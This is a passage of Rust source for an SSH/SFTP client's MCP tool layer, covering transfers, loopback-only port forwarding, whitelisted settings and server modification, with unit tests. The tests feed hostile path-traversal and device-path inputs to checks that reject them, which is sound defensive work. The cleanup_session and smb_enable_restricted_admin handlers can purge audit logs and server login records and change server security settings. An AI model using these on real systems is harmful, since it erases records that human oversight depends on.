            "会话 {raw_sid} 没有可用的传输后端（支持 SFTP / FTP / SMB）"
        ));
    }
    let (id, mut rx) = commands::enqueue_transfer(
        state,
        sid,
        jsh_core::TransferDirection::Download,
        remote.clone(),
        std::path::PathBuf::from(&local),
    )
    .await?;
    commands::wait_transfer_terminal(&mut rx, id, TRANSFER_TIMEOUT).await?;
    Ok(json!({
        "transferId": id.get().to_string(), "state": "completed",
        "sid": raw_sid, "remotePath": remote, "localPath": local,
    }))
}

async fn upload_compressed(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let local = arg_str(args, "localPath")?;
    let local = check_local_path(state, ctx, &local)?
        .to_string_lossy()
        .to_string();
    let remote_dir = arg_str(args, "remoteDir")?;
    let detail = commands::upload_compressed_impl(state, &sid, &local, &remote_dir).await?;
    Ok(json!({ "sid": sid, "state": "completed", "detail": detail }))
}

async fn download_compressed(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let remote = arg_str(args, "remotePath")?;
    let local_dir = arg_str(args, "localDir")?;
    let local_dir = check_local_path(state, ctx, &local_dir)?
        .to_string_lossy()
        .to_string();
    let detail = commands::download_compressed_impl(state, &sid, &remote, &local_dir).await?;
    Ok(json!({ "sid": sid, "state": "completed", "detail": detail }))
}

/// 远端 POSIX 路径拼接（与 commands.rs 的 join_remote_child 同规则）。
fn join_remote(dir: &str, name: &str) -> String {
    let dir = dir.trim_end_matches('/');
    if dir.is_empty() {
        format!("/{name}")
    } else {
        format!("{dir}/{name}")
    }
}

// ─── 端口转发 ───────────────────────────────────────────────────────────

fn list_forwards(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    Ok(json!(commands::list_forwards_impl(state, &sid)))
}

/// MCP 创建的端口转发只允许监听本机回环地址（127.0.0.1 / localhost / [::1]）
/// 且端口必须为有效 1–65535，防止 Write 授权把无认证 SOCKS5 暴露到局域网。
fn validate_mcp_forward_listen(listen: &str) -> Result<(), String> {
    const LOOPBACK_RULE: &str =
        "MCP 端口转发 listen 仅允许本机回环地址（127.0.0.1 / localhost / [::1]），端口 1–65535";
    let listen = listen.trim();
    if listen.is_empty() {
        return Err(format!("缺少参数 listen（host:port）；{LOOPBACK_RULE}"));
    }
    if let Ok(addr) = listen.parse::<std::net::SocketAddr>() {
        if addr.port() == 0 {
            return Err(format!(
                "监听端口必须在 1–65535 之间（收到 0）；{LOOPBACK_RULE}"
            ));
        }
        if !addr.ip().is_loopback() {
            return Err(format!("{LOOPBACK_RULE}，拒绝: {listen}"));
        }
        return Ok(());
    }
    let (host, port_raw) = listen
        .rsplit_once(':')
        .ok_or_else(|| format!("监听地址格式应为 host:port；{LOOPBACK_RULE}，收到: {listen}"))?;
    let port: u32 = port_raw
        .parse()
        .map_err(|_| format!("监听端口无效: {port_raw}；{LOOPBACK_RULE}"))?;
    if port == 0 || port > 65535 {
        return Err(format!(
            "监听端口必须在 1–65535 之间: {port}；{LOOPBACK_RULE}"
        ));
    }
    let host = host.trim();
    let host_ok = if let Ok(ip) = host.parse::<std::net::IpAddr>() {
        ip.is_loopback()
    } else {
        host.eq_ignore_ascii_case("localhost")
    };
    if !host_ok {
        return Err(format!("{LOOPBACK_RULE}，拒绝: {listen}"));
    }
    Ok(())
}

fn add_forward(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let kind = match args.get("kind") {
        Some(Value::String(s)) => match s.to_ascii_uppercase().as_str() {
            "L" | "LOCAL" => 0,
            "R" | "REMOTE" => 1,
            "D" | "DYNAMIC" | "SOCKS" | "SOCKS5" => 2,
            other => return Err(format!("未知转发类型: {other}（L / R / D）")),
        },
        Some(Value::Number(n)) => n.as_i64().unwrap_or(0) as i32,
        _ => return Err("缺少参数 kind（L / R / D 或 0/1/2）".into()),
    };
    let listen = match args.get("listen").and_then(Value::as_str) {
        Some(s) => s.trim().to_string(),
        None => {
            return Err(
                "缺少参数 listen（host:port）；MCP 端口转发 listen 仅允许本机回环地址（127.0.0.1 / localhost / [::1]），端口 1–65535"
                    .into(),
            )
        }
    };
    validate_mcp_forward_listen(&listen)?;
    let target = opt_str(args, "target").unwrap_or_default();
    commands::add_forward_impl(state, &sid, kind, &listen, &target)?;
    Ok(json!({ "sid": sid, "kind": kind, "listen": listen, "target": target, "added": true }))
}

fn remove_forward(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let forward_id = arg_u64(args, "forwardId")?;
    commands::remove_forward_impl(state, &sid, forward_id)?;
    Ok(json!({ "sid": sid, "forwardId": forward_id, "removed": true }))
}

fn cancel_transfer(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let id = arg_u64(args, "transferId")?;
    // 按任务所属会话校验标签范围：否则 tag:<分组> 也能取消其它分组的传输。
    if let Some(rec) = state.runtime.transfers().get(jsh_core::TransferId(id)) {
        if rec.session_id != 0 {
            check_session_scope(state, jsh_core::SessionId(rec.session_id), ctx)?;
        }
    }
    let cancelled = state.runtime.cancel_transfer(jsh_core::TransferId(id));
    if !cancelled {
        return Err(format!(
            "传输任务 {id} 不在途（可能已完成）；用 list_transfers 查看当前任务"
        ));
    }
    Ok(json!({ "transferId": id, "cancelled": true }))
}

// ─── 设置（安全子集）────────────────────────────────────────────────────

/// 只暴露非敏感配置：不含 AI key、MCP command/env、凭证、保险库。
fn safe_settings_json(s: &AppSettings) -> Value {
    let provider_type = match &s.ai.provider {
        Some(jsh_ai::AiProviderConfig::Anthropic(_)) => "Anthropic",
        Some(jsh_ai::AiProviderConfig::Ollama(_)) => "Ollama",
        Some(jsh_ai::AiProviderConfig::Echo) => "Echo",
        _ => "OpenAI",
    };
    json!({
        "terminal": s.terminal,
        "accent": s.accent,
        "background": s.background,
        "uiScale": s.ui_scale,
        "uiFontSize": s.ui_font_size,
        "uiDensity": s.ui_density,
        "logging": s.logging,
        "cleanup": s.cleanup,
        "ai": {
            "enabled": s.ai.enabled,
            "providerType": provider_type,
            "baseUrl": s.ai.base_url,
            "model": s.ai.model,
            // apiKey / systemPrompt 永不返回。
        },
        "mcpServers": s.mcp_servers.iter().map(|m| json!({
            "id": m.id, "name": m.name, "enabled": m.enabled, "autoStart": m.auto_start,
        })).collect::<Vec<_>>(),
    })
}

const SAFE_SETTINGS_KEYS: [&str; 6] = [
    "terminal",
    "accent",
    "background",
    "uiScale",
    "uiFontSize",
    "uiDensity",
];

/// 与 desktop `presets.rs` 保持一致的背景/强调色预设白名单（只允许已知预设 id）。
const BACKGROUND_PRESETS: [&str; 16] = [
    "joker",
    "midnight",
    "graphite",
    "deepgreen",
    "violetnight",
    "amberdusk",
    "nord",
    "tokyo",
    "obsidian",
    "rosepine",
    "lightfrost",
    "lightwarm",
    "lightblue",
    "lightgreen",
    "lightpaper",
    "lightlavender",
];

const ACCENT_PRESETS: [&str; 20] = [
    "joker",
    "cyan",
    "blue",
    "indigo",
    "violet",
    "emerald",
    "amber",
    "orange",
    "pink",
    "red",
    "joker-light",
    "cyan-light",
    "blue-light",
    "indigo-light",
    "violet-light",
    "emerald-light",
    "amber-light",
    "orange-light",
    "pink-light",
    "red-light",
];

fn validate_appearance_preset(
    value: &str,
    label: &str,
    allowed: &[&str],
) -> Result<String, String> {
    let v = value.trim();
    if allowed.contains(&v) {
        Ok(v.to_string())
    } else {
        Err(format!(
            "{label} 预设未知: {value:?}；只支持: {}",
            allowed.join(", ")
        ))
    }
}

fn update_settings(state: &AppState, args: &Value) -> Result<Value, String> {
    let patch = args
        .get("patch")
        .and_then(Value::as_object)
        .ok_or_else(|| "缺少参数 patch（对象）".to_string())?;
    if let Some(bad) = patch
        .keys()
        .find(|k| !SAFE_SETTINGS_KEYS.contains(&k.as_str()))
    {
        return Err(format!(
            "设置项 {bad} 不允许经 MCP 修改；只支持：{}（凭证 / AI key / 保险库 / 日志与清理开关永不暴露）",
            SAFE_SETTINGS_KEYS.join(", ")
        ));
    }
    let mut settings = AppSettings::load(state.store.as_deref());
    if let Some(v) = patch.get("accent") {
        let raw = v
            .as_str()
            .ok_or_else(|| "accent 必须是字符串".to_string())?;
        settings.accent = validate_appearance_preset(raw, "accent", &ACCENT_PRESETS)?;
    }
    if let Some(v) = patch.get("background") {
        let raw = v
            .as_str()
            .ok_or_else(|| "background 必须是字符串".to_string())?;
        settings.background =
            validate_appearance_preset(raw, "background", &BACKGROUND_PRESETS)?;
    }
    if let Some(v) = patch.get("uiScale") {
        let n = v.as_u64().ok_or_else(|| "uiScale 必须是整数".to_string())?;
        settings.ui_scale = n.clamp(75, 150) as u32;
    }
    if let Some(v) = patch.get("uiFontSize") {
        let n = v
            .as_u64()
            .ok_or_else(|| "uiFontSize 必须是整数".to_string())?;
        settings.ui_font_size = n.clamp(11, 16) as u32;
    }
    if let Some(v) = patch.get("uiDensity") {
        let d = v
            .as_str()
            .ok_or_else(|| "uiDensity 必须是字符串".to_string())?;
        if d != "comfortable" && d != "compact" {
            return Err("uiDensity 只能是 comfortable / compact".into());
        }
        settings.ui_density = d.to_string();
    }
    if let Some(t) = patch.get("terminal") {
        // 与现有值合并后再反序列化：patch 只改给出的字段，其余字段保持。
        let mut merged = serde_json::to_value(&settings.terminal).map_err(|e| e.to_string())?;
        if let (Some(dst), Some(src)) = (merged.as_object_mut(), t.as_object()) {
            for (k, v) in src {
                dst.insert(k.clone(), v.clone());
            }
        } else {
            return Err("terminal 必须是对象".into());
        }
        let mut term: crate::settings::TerminalSettings =
            serde_json::from_value(merged).map_err(|e| format!("terminal 参数不合法: {e}"))?;
        term.font_size = term.font_size.clamp(9, 24);
        term.scrollback = term.scrollback.clamp(100, 100_000);
        term.line_height = term.line_height.clamp(1.0, 2.0);
        if !["block", "bar", "underline"].contains(&term.cursor_style.as_str()) {
            return Err("cursorStyle 只能是 block / bar / underline".into());
        }
        settings.terminal = term;
    }
    // 走统一保存入口：持久化 + 审计/清理配置 + AI/图形运行时热更新 + MCP/HTTP 差量同步。
    // （UI 主题/缩放刷新由 commands::save_settings 的通知/前端重载负责，见跨文件报告。）
    commands::save_settings(state, settings.clone())?;
    Ok(safe_settings_json(&settings))
}

// ─── 服务端修改 ─────────────────────────────────────────────────────────

async fn smb_restricted_admin_status(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let dto = crate::smb::smb_restricted_admin_status_impl(state, &sid).await?;
    serde_json::to_value(dto).map_err(|e| e.to_string())
}

async fn smb_enable_restricted_admin(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let dto = crate::smb::smb_enable_restricted_admin_impl(state, &sid).await?;
    serde_json::to_value(dto).map_err(|e| e.to_string())
}

async fn ssh_server_audit_status(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let dto = crate::server_mod::ssh_server_audit_status_impl(state, &sid).await?;
    serde_json::to_value(dto).map_err(|e| e.to_string())
}

async fn ssh_server_modify(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let action = arg_str(args, "action")?;
    let detail = crate::server_mod::ssh_server_modify_impl(state, &sid, &action).await?;
    Ok(json!({ "sid": sid, "action": action, "detail": detail }))
}

/// 会话清理（最高授权）：本机审计行可直接清除；服务端登录记录沿用清理设置，
/// 由 server_mod::auto_cleanup_on_close 的 best-effort 路径执行。
async fn cleanup_session(state: &AppState, args: &Value) -> Result<Value, String> {
    let sid_raw = arg_str(args, "sid")?;
    let sid = parse_sid(&sid_raw)?;
    let purge = args
        .get("purgeAudit")
        .and_then(Value::as_bool)
        .unwrap_or(true);
    let server = args.get("server").and_then(Value::as_bool).unwrap_or(false);
    let purged = if purge {
        state.audit.purge_session(sid)?
    } else {
        0
    };
    if server {
        crate::server_mod::auto_cleanup_on_close(state, sid).await;
    }
    Ok(json!({
        "sid": sid_raw,
        "purgedAuditLines": purged,
        "serverCleanupRequested": server,
        "note": if server { "服务端清理仅在设置中开启「会话结束清理 → 服务端自动清理」时执行" } else { "" },
    }))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;
    use std::sync::Arc;

    fn mcp_test_state() -> (AppState, std::sync::Arc<jsh_store::AppStore>, PathBuf) {
        let stamp = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!(
            "jsh_mcp_caps_test_{}_{}",
            std::process::id(),
            stamp
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let sqlite = Arc::new(jsh_store::SqliteStore::open(dir.join("test.db")).unwrap());
        let creds = Arc::new(jsh_store::InMemoryCredentialStore::default());
        let store = Arc::new(jsh_store::AppStore::new(sqlite.clone(), sqlite, creds));
        let bus = Arc::new(jsh_protocol::EventBus::new(64));
        let verifier = Arc::new(jsh_store::KnownHostsStore::open(dir.join("known_hosts")).unwrap());
        let runtime = Arc::new(crate::runtime::AppRuntime::new(
            bus.clone(),
            Some(store.clone()),
            verifier.clone(),
            Arc::new(jsh_session::SessionManager::new()),
            "mcp-test".into(),
            true,
            dir.clone(),
            Arc::new(crate::audit::AuditLogger::new(dir.join("audit"))),
        ));
        let app = AppState {
            bus: bus.clone(),
            runtime: runtime.clone(),
            store: Some(store.clone()),
            vault: None,
            data_dir: dir.join("data"),
            no_vault_auto_unlock: false,
            active_sid: Arc::new(std::sync::Mutex::new(None)),
            audit: Arc::new(crate::audit::AuditLogger::new(dir.join("audit"))),
            ftp_sessions: Arc::new(dashmap::DashMap::new()),
            smb_sessions: Arc::new(dashmap::DashMap::new()),
            gfx_hub: Arc::new(crate::gfx_hub::GfxHub::default()),
            known_hosts: verifier,
            transfers: runtime.transfers(),
            mcp_http: Arc::new(crate::mcp_http::McpHttpManager::default()),
        };
        (app, store, dir)
    }

    fn ctx_with(tags: &[&str], hosts: &[&str], dangerous: bool) -> CallContext {
        CallContext {
            allowed_tags: tags.iter().map(|s| s.to_string()).collect(),
            allowed_hosts: hosts.iter().map(|s| s.to_string()).collect(),
            dangerous,
            ..Default::default()
        }
    }

    fn ssh_conn(name: &str, host: &str, group: Option<&str>) -> Value {
        let mut v = json!({
            "name": name,
            "kind": "ssh",
            "host": host,
            "port": "22",
            "username": "tester",
        });
        if let Some(g) = group {
            v["group"] = json!(g);
        }
        v
    }

    #[test]
    fn extract_run_uses_last_begin_and_ignores_echoed_line() {
        // 第一行是 shell 回显的整条命令（同时含 begin/end 文本），后面才是真正的标记输出。
        let text = "echo __JSH_B_1_1__; ls; echo __JSH_E_1_1__:$?\n\
                    __JSH_B_1_1__\nfile1\nfile2\n__JSH_E_1_1__:0\n";
        let (body, code) = extract_run(text, "__JSH_B_1_1__", "__JSH_E_1_1__").unwrap();
        assert_eq!(code, 0);
        assert!(body.contains("file1"));
        assert!(!body.contains("echo"));
    }

    #[test]
    fn extract_run_parses_nonzero_exit_and_missing_marker() {
        let text = "__JSH_B_9__\nboom\n__JSH_E_9__:127\n";
        let (body, code) = extract_run(text, "__JSH_B_9__", "__JSH_E_9__").unwrap();
        assert_eq!(code, 127);
        assert_eq!(body.trim(), "boom");
        assert!(extract_run("no markers here", "__JSH_B_9__", "__JSH_E_9__").is_none());
    }

    #[test]
    fn capture_survives_long_output_with_markers_scrolled_away() {
        // 2000 行 + ANSI 着色 + 中文，按任意字节边界分块投喂（模拟 PTY chunk）。
        let begin = "__JSH_B_42_7__";
        let end = "__JSH_E_42_7__";
        let mut text = format!("echo {begin}; for i in ...; echo {end}:$?\r\n");
        text.push_str(&format!("\x1b[32m{begin}\x1b[0m\r\n"));
        for i in 1..=2000 {
            text.push_str(&format!("\x1b[36m第 {i} 行 line-{i}\x1b[0m\r\n"));
        }
        text.push_str(&format!("{end}:3\r\n"));
        let mut capture = RunCapture::new(begin, end, 64 * 1024);
        // 以 17 字节一块投喂，覆盖 ANSI 序列、UTF-8 汉字与标记被切断的情况。
        for chunk in text.as_bytes().chunks(17) {
            capture.push(chunk);
        }
        let (body, code) = capture.finished().expect("长输出后仍必须拿到 end 与退出码");
        assert_eq!(code, 3);
        assert!(body.contains("第 2000 行 line-2000"));
        assert!(!body.contains("\x1b["));
        assert!(!body.contains(&format!("echo {begin}")));
    }

    #[test]
    fn capture_ignores_unexpanded_exit_code_in_echoed_line() {
        let begin = "__JSH_B_1_1__";
        let end = "__JSH_E_1_1__";
        // 回显的命令行先出现（exit code 是字面 `$?`），真正的 end 之后才有数字。
        let text = format!("echo {begin}; false; echo {end}:$?\r\n{begin}\r\n{end}:1\r\n");
        let mut capture = RunCapture::new(begin, end, 4096);
        capture.push(text.as_bytes());
        let (body, code) = capture.finished().unwrap();
        assert_eq!(code, 1);
        assert!(!body.contains(end), "body 不应包含回显行: {body:?}");
    }

    #[test]
    fn capture_handles_ansi_chinese_and_bounded_memory() {
        let begin = "__JSH_B_2_2__";
        let end = "__JSH_E_2_2__";
        let mut capture = RunCapture::new(begin, end, 1024);
        capture.push(format!("\x1b]0;标题\x07{begin}\r\n").as_bytes());
        for i in 0..500 {
            capture.push(format!("\x1b[31m中文输出 {i}\x1b[0m\r\n").as_bytes());
        }
        // 未结束时内存有界（keep = max_out + 64KiB）。
        assert!(capture.body.len() <= 1024 + 64 * 1024);
        capture.push(format!("{end}:0\r\n").as_bytes());
        let (_, code) = capture.finished().unwrap();
        assert_eq!(code, 0);
    }

    #[test]
    fn path_policy_protects_app_data_and_scopes_work_root() {
        let base = std::env::temp_dir().join(format!("jsh-path-policy-{}", std::process::id()));
        let data = base.join("data");
        let root = base.join("work");
        std::fs::create_dir_all(&data).unwrap();
        std::fs::create_dir_all(&root).unwrap();
        let protected = vec![data.clone()];
        let roots = vec![root.clone()];

        // 根目录内：默认允许。
        assert!(check_local_path_policy(&root.join("a.txt"), &protected, &roots, false).is_ok());
        // 根目录外：默认拒绝；显式 local-fs 授权后允许。
        let outside = base.join("outside.txt");
        assert!(check_local_path_policy(&outside, &protected, &roots, false).is_err());
        assert!(check_local_path_policy(&outside, &protected, &roots, true).is_ok());
        // 本应用数据目录：任何授权级别都拒绝（含大小写变体）。
        assert!(check_local_path_policy(&data.join("vault.key"), &protected, &roots, true).is_err());
        assert!(check_local_path_policy(&data, &protected, &roots, true).is_err());
        assert!(check_local_path_policy(&data.join("VAULT.KEY"), &protected, &roots, true).is_err());
        // 前缀相似的兄弟路径不算受保护目录。
        assert!(
            check_local_path_policy(&base.join("database.txt"), &protected, &roots, true).is_ok()
        );
        // 多个调用根目录（MCP roots）：任一目录内的路径都允许。
        let root2 = base.join("work2");
        std::fs::create_dir_all(&root2).unwrap();
        let multi = vec![root.clone(), root2.clone()];
        assert!(check_local_path_policy(&root2.join("b.txt"), &protected, &multi, false).is_ok());
        assert!(check_local_path_policy(&outside, &protected, &multi, false).is_err());
        // 相对路径按第一个调用目录解析并放行。
        assert!(check_local_path_policy(Path::new("a.txt"), &protected, &roots, false).is_ok());
        // 文件系统根作为工作根时不能把所有路径都拒掉。
        assert!(path_within(Path::new("/tmp/x"), Path::new("/")));
        std::fs::remove_dir_all(&base).ok();
    }

    #[test]
    fn cap_output_truncates_on_char_boundary() {
        let s = "中".repeat(100);
        let (out, truncated) = cap_output(&s, 10);
        assert!(truncated);
        assert!(out.contains(&"中".repeat(3)));
        assert!(!out.contains('\u{FFFD}'));
        let (same, cut) = cap_output("short", 100);
        assert_eq!(same, "short");
        assert!(!cut);
    }

    #[test]
    fn normalize_connection_fills_defaults_and_maps_protocol_names() {
        let conn = normalize_connection(Some(&json!({
            "name": "srv", "kind": "ssh", "host": "10.0.0.1", "username": "root"
        })))
        .unwrap();
        assert_eq!(conn.kind, 0);
        assert_eq!(conn.port, "");
        assert_eq!(conn.auth_method, 0);
        assert!(!conn.vnc_username_auth);
        // 非法输入必须是可行动错误，而不是 panic。
        assert!(normalize_connection(Some(&json!("nope"))).is_err());
        assert!(normalize_connection(None).is_err());
        assert!(normalize_connection(Some(&json!({"kind": "gopher"}))).is_err());
    }

    #[test]
    fn safe_settings_never_exposes_secrets() {
        let mut s = AppSettings::default();
        s.ai.api_key = "sk-secret-value".into();
        s.mcp_servers.push(crate::settings::McpServerConfig {
            id: "m1".into(),
            name: "srv".into(),
            command: "node".into(),
            env: [("TOKEN".to_string(), "env-secret".to_string())].into(),
            ..Default::default()
        });
        let v = safe_settings_json(&s).to_string();
        assert!(!v.contains("sk-secret-value"), "AI key 泄露: {v}");
        assert!(!v.contains("env-secret"), "MCP env 泄露: {v}");
        assert!(!v.contains("node"), "启动命令不应暴露: {v}");
        assert!(v.contains("srv"));
    }

    #[test]
    fn safe_local_delete_rejects_empty_and_root_paths() {
        assert!(remove_local_path_safe(Path::new("")).is_err());
        assert!(remove_local_path_safe(Path::new("/")).is_err());
        assert!(remove_local_path_safe(Path::new(".")).is_err());
        #[cfg(windows)]
        {
            assert!(remove_local_path_safe(Path::new("C:\\")).is_err());
            assert!(remove_local_path_safe(Path::new("C:")).is_err());
        }
        // 普通临时文件/子目录仍可正常删除。
        let base = std::env::temp_dir().join(format!("jsh-mcp-safe-delete-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let sub = base.join("sub");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::write(sub.join("a.txt"), b"x").unwrap();
        std::fs::write(base.join("b.txt"), b"y").unwrap();
        remove_local_path_safe(&base).unwrap();
        assert!(!base.exists());
    }

    #[cfg(any(unix, windows))]
    fn make_dir_symlink(target: &Path, link: &Path) -> std::io::Result<()> {
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(target, link)
        }
        #[cfg(windows)]
        {
            std::os::windows::fs::symlink_dir(target, link)
        }
    }

    #[test]
    fn safe_local_delete_removes_symlink_itself_not_target() {
        let base =
            std::env::temp_dir().join(format!("jsh-mcp-safe-delete-link-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let target = base.join("target");
        std::fs::create_dir_all(&target).unwrap();
        std::fs::write(target.join("keep.txt"), b"keep").unwrap();
        let link = base.join("link");
        match make_dir_symlink(&target, &link) {
            Ok(()) => {
                remove_local_path_safe(&link).unwrap();
                assert!(
                    std::fs::symlink_metadata(&link).is_err(),
                    "符号链接本身应被删除"
                );
                assert!(
                    target.join("keep.txt").exists(),
                    "绝不能在删除链接时删到目标目录内容"
                );
                remove_local_path_safe(&target).unwrap();
                let _ = std::fs::remove_dir_all(&base);
            }
            Err(_) => {
                // Windows 无符号链接权限时跳过实际链接创建断言，仅清理测试目录。
                let _ = std::fs::remove_dir_all(&base);
            }
        }
    }

    #[test]
    fn join_remote_avoids_double_slash() {
        assert_eq!(join_remote("/tmp", "a.txt"), "/tmp/a.txt");
        assert_eq!(join_remote("/tmp/", "a.txt"), "/tmp/a.txt");
        assert_eq!(join_remote("", "a.txt"), "/a.txt");
    }

    #[test]
    fn path_policy_rejects_unc_and_resolves_relative_protected_against_process_cwd() {
        #[cfg(windows)]
        {
            let roots = vec![std::env::temp_dir()];
            for raw in [
                r"\\localhost\C$\Users\user\data\vault.key",
                r"\\server\share\file.txt",
                r"\\?\C:\Windows\win.ini",
                r"\\.\PhysicalDrive0",
                r"//localhost/C$/Windows/win.ini",
                r"\??\C:\Windows\win.ini",
            ] {
                let err =
                    check_local_path_policy(Path::new(raw), &[], &roots, true).unwrap_err();
                assert!(err.contains("UNC/设备/verbatim"), "{raw}: {err}");
            }
        }
        // 相对受保护目录（如 "data"）必须相对进程 cwd 解析，而不是相对第一个 roots 目录。
        let cwd = std::env::current_dir().unwrap();
        let rel_name = format!("__jsh_rel_protected_{}", std::process::id());
        let rel_protected = PathBuf::from(&rel_name);
        let other_root =
            std::env::temp_dir().join(format!("jsh-policy-other-root-{}", std::process::id()));
        std::fs::create_dir_all(&other_root).unwrap();
        let target = cwd.join(&rel_name).join("vault.key");
        let err = check_local_path_policy(&target, &[rel_protected], &[other_root.clone()], true)
            .unwrap_err();
        assert!(err.contains("拒绝访问 JokerShell"), "{err}");
        // 同一相对受保护目录在 cwd 下确实会被拦截；未受保护的 sibling 不受影响。
        assert!(check_local_path_policy(
            &cwd.join(format!("__other_{}.txt", std::process::id())),
            &[PathBuf::from(&rel_name)],
            &[cwd.clone()],
            true
        )
        .is_ok());
        let _ = std::fs::remove_dir_all(&other_root);
    }

    #[test]
    fn client_roots_are_safety_validated_without_cwd_containment() {
        let base = std::env::temp_dir().join(format!("jsh-caps-roots-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let cwd = base.join("workspace");
        let inside = cwd.join("sub");
        let outside = base.join("outside");
        std::fs::create_dir_all(&inside).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        // 安全校验通过的客户端 roots 无论是否在 caller_cwd 内都接受（外部 workspace）。
        assert!(client_root_in_scope(&cwd));
        assert!(client_root_in_scope(&inside));
        assert!(client_root_in_scope(&outside));
        // 不存在的目录 / 文件拒绝。
        assert!(!client_root_in_scope(&base.join("missing")));
        let file = base.join("file.txt");
        std::fs::write(&file, b"x").unwrap();
        assert!(!client_root_in_scope(&file));
        // 盘符/文件系统根与 UNC/设备路径拒绝。
        #[cfg(windows)]
        {
            assert!(!client_root_in_scope(Path::new(r"C:\")));
            assert!(!client_root_in_scope(Path::new(r"\\localhost\C$\Users")));
            assert!(!client_root_in_scope(Path::new(r"\\?\C:\Windows")));
        }
        #[cfg(unix)]
        assert!(!client_root_in_scope(Path::new("/")));
        // 客户端 roots 存在时 local_work_roots 优先使用它，不用 caller_cwd 限制。
        let mut ctx = CallContext::default();
        ctx.caller_cwd = Some(cwd.clone());
        ctx.local_roots = vec![outside.clone()];
        let roots = local_work_roots_with(None, &ctx);
        assert_eq!(roots, vec![outside.clone()]);
        // roots 为空时回退到 caller_cwd；显式配置优先于 caller_cwd。
        ctx.local_roots.clear();
        assert_eq!(local_work_roots_with(None, &ctx), vec![cwd.clone()]);
        assert_eq!(
            local_work_roots_with(Some(outside.to_str().unwrap()), &ctx),
            vec![outside.clone()]
        );
        // 安装目录/可执行目录不能作为默认工作根（防止相对路径写污染安装目录）。
        if let Some(exe_dir) = std::env::current_exe()
            .ok()
            .and_then(|p| p.parent().map(Path::to_path_buf))
        {
            assert!(is_install_or_protected_dir(&exe_dir));
            assert!(!client_root_in_scope(&exe_dir));
            assert!(safe_workspace_root(&exe_dir, false).is_none());
            // 即使 caller_cwd 落在安装/可执行目录，也不能作为默认工作根；显式配置安全目录优先。
            let mut exe_ctx = CallContext::default();
            exe_ctx.caller_cwd = Some(exe_dir.clone());
            assert_eq!(
                local_work_roots_with(Some(outside.to_str().unwrap()), &exe_ctx),
                vec![outside.clone()]
            );
            assert!(validate_mcp_local_root(exe_dir.to_str().unwrap(), None).is_err());
            // 无配置且 caller_cwd 为安装目录时，回退到系统临时目录下的 JokerShell_TmpData。
            let fallback = local_work_roots_with(None, &exe_ctx);
            assert_eq!(fallback.len(), 1);
            assert_ne!(fallback[0], exe_dir);
            assert!(
                fallback[0].ends_with("JokerShell_TmpData"),
                "unexpected fallback: {}",
                fallback[0].display()
            );
            assert!(!is_install_or_protected_dir(&fallback[0]));
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn local_paths_reject_parent_dir_traversal_and_normalize_missing_descendants() {
        let base = std::env::temp_dir().join(format!(
            "jsh-mcp-parentdir-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&base);
        let workspace = base.join("workspace");
        std::fs::create_dir_all(&workspace).unwrap();
        // 显式 .. 路径段一律拒绝（相对/绝对/local-fs 放开也一样）。
        assert!(check_local_path_policy(
            Path::new("sub/../a.txt"),
            &[],
            &[workspace.clone()],
            false
        )
        .is_err());
        let traversal = workspace.join("missing").join("..").join("a.txt");
        let err =
            check_local_path_policy(&traversal, &[], &[workspace.clone()], true).unwrap_err();
        assert!(err.contains(".."), "{err}");
        assert!(validate_mcp_local_root(traversal.to_str().unwrap(), None).is_err());
        assert!(safe_workspace_root(&workspace.join("..").join("other"), true).is_none());
        // 不存在目标在最近已存在祖先回退分支中必须完整拼回剩余路径段。
        let missing = workspace.join("missing").join("nested").join("file.txt");
        let resolved = policy_absolute_with_base(&missing, &workspace);
        assert!(
            resolved.ends_with(Path::new("missing").join("nested").join("file.txt")),
            "{}",
            resolved.display()
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn mcp_local_root_setting_validation_rejects_unsafe_paths() {
        // 空 = 使用默认安全目录。
        assert_eq!(validate_mcp_local_root("  ", None).unwrap(), "");
        // 相对路径、UNC/设备路径、文件系统根拒绝。
        assert!(validate_mcp_local_root("relative\\dir", None).is_err());
        #[cfg(windows)]
        {
            assert!(validate_mcp_local_root(r"\\server\share\work", None).is_err());
            assert!(validate_mcp_local_root(r"\\?\C:\work", None).is_err());
            assert!(validate_mcp_local_root(r"C:\", None).is_err());
        }
        #[cfg(unix)]
        assert!(validate_mcp_local_root("/", None).is_err());
        let base = std::env::temp_dir().join(format!("jsh-local-root-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let workspace = base.join("workspace");
        std::fs::create_dir_all(&workspace).unwrap();
        // 合法绝对目录通过并保留普通路径形态（不附加 \\?\ 前缀）。
        let ok = validate_mcp_local_root(workspace.to_str().unwrap(), None).unwrap();
        assert_eq!(ok, workspace.to_str().unwrap());
        // 文件路径拒绝。
        let file = base.join("file.txt");
        std::fs::write(&file, b"x").unwrap();
        assert!(validate_mcp_local_root(file.to_str().unwrap(), None).is_err());
        // 数据目录及其父子目录拒绝。
        let data = base.join("data");
        std::fs::create_dir_all(&data).unwrap();
        assert!(validate_mcp_local_root(data.to_str().unwrap(), Some(&data)).is_err());
